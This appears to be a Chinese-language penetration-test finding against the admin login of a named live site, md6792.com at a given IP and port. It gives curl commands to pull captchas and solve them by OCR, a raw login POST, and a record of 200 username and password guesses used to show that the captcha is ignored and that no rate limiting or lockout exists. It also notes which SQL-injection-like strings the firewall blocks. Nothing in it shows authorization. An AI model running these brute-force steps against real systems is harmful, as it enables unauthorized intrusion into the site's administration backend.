## 结论
主站同后端 vhost（20.255.185.243:9009，Host: md6792.com）的 admin 后台登录面（POST /admin/login）：
- **验证码完全不生效**：用 ddddocr 真实识别 /admin/verify/index 图形码真值后提交，与假值/空值/噪声码逐字节同一响应（200 / 51B / md5 055469a029efaa9a81317ca9e11f9146 = `<script>alert("用户或密码错误！");</script>`）——口令层先于验证码层返回合并提示，验证码分支不可观测
- **零频控 / 零账号锁定 / 零延迟跃升**：累计 200 组用户名×口令组合（30 用户名 × 60 口令族）全部同形收敛，无 429、无锁定
- 真实管理员口令不在常见平台默认口令族内（200 组零命中），当前未取得后台权限，但**防护面为零 = 无限速凭据强度验证面**
- 缺 rememberme 字段时回 500/6642B ThinkPHP 调试页（证明 51B 收敛是应用层真实业务拒绝，不是统一拦截伪装 200）

## 前置条件
- 无（登录面免鉴权可达）
- 绕过 DNS：`--resolve md6792.com:9009:20.255.185.243`
- ddddocr（三识别器投票：raw / beta / 2x 增强）

## 复现步骤
1) 取验证码真值
   `curl -sk --noproxy '*' --resolve md6792.com:9009:20.255.185.243 -c jar -b jar "https://md6792.com:9009/admin/verify/index" -o cap.png`
   → 200 / image/png / 240x75 PNG（688~1515B，随会话变化）
   用 ddddocr 识别出 4 位字母数字真值（实测样本 kktw / 7zch / mqwa）

2) 提交（带真值 / 假值 / 空 / 噪声码各一发）
   ```
   POST /admin/login HTTP/1.1
   Host: md6792.com:9009
   Content-Type: application/x-www-form-urlencoded
   X-Requested-With: XMLHttpRequest
   Cookie: (同 jar PHPSESSID)

   username=admin&password=Zx9Qm2Lp7Rt4&code=kktw&captcha_type=5&rememberme=1
   ```
   → 全部 HTTP 200 / 51B `<script>alert("用户或密码错误！");</script>`（逐字节同形）

3) 频控/锁定核验：同一形状连打 50 次（username∈{admin,administrator,root,md6792}× 平台默认口令族），单线程间隔 1.4s
   → 50/50 全部 200 / 51B / 同一 md5；distinct(http,size,md5)=1 种；无 429、无锁定、无延迟跃升

4) 排除静默成功（必做）：字典轮结束后带同 jar
   `GET /admin/index` → 200 / 1879B（未登录页）、`GET /admin/order/index` → 200 / 58B（parent.location.href='/admin/login.html'）
   与未登录门形状逐字节一致；jar 内仅 PHPSESSID、无身份 Cookie

5) 形状校验通路对照（证明 51B 是应用层拒绝）
   缺 rememberme 字段 → HTTP 500 / 6642B ThinkPHP 调试页（非 51B）

## 判据
- 真值/假值/空/噪声码**逐字节同响应** ⇒ 验证码不参与校验
- 连续多组口令全部同形、无 429/锁定/延迟 ⇒ 无限速
- 成功判据只能是后台页形状变化（/admin/index 不再是 1879B 未登录页）；否则一律按失败处理

## 失败/误判常见原因
- 只看 51B 文案就断言"验证码挡住爆破"：错，文案是口令层先返回
- 用 OCR 识别值但换会话提交：验证码与会话绑定（同 jar 才算真值对照）
- 请求体含 `' or '` 等序列会被 openresty 特征拦截回 403/552B——这不是频控，干净请求立即恢复 200，别误判为封禁
- 遇到 429/锁定/验证码拒绝文本任一现象，本结论即失效（证伪条件）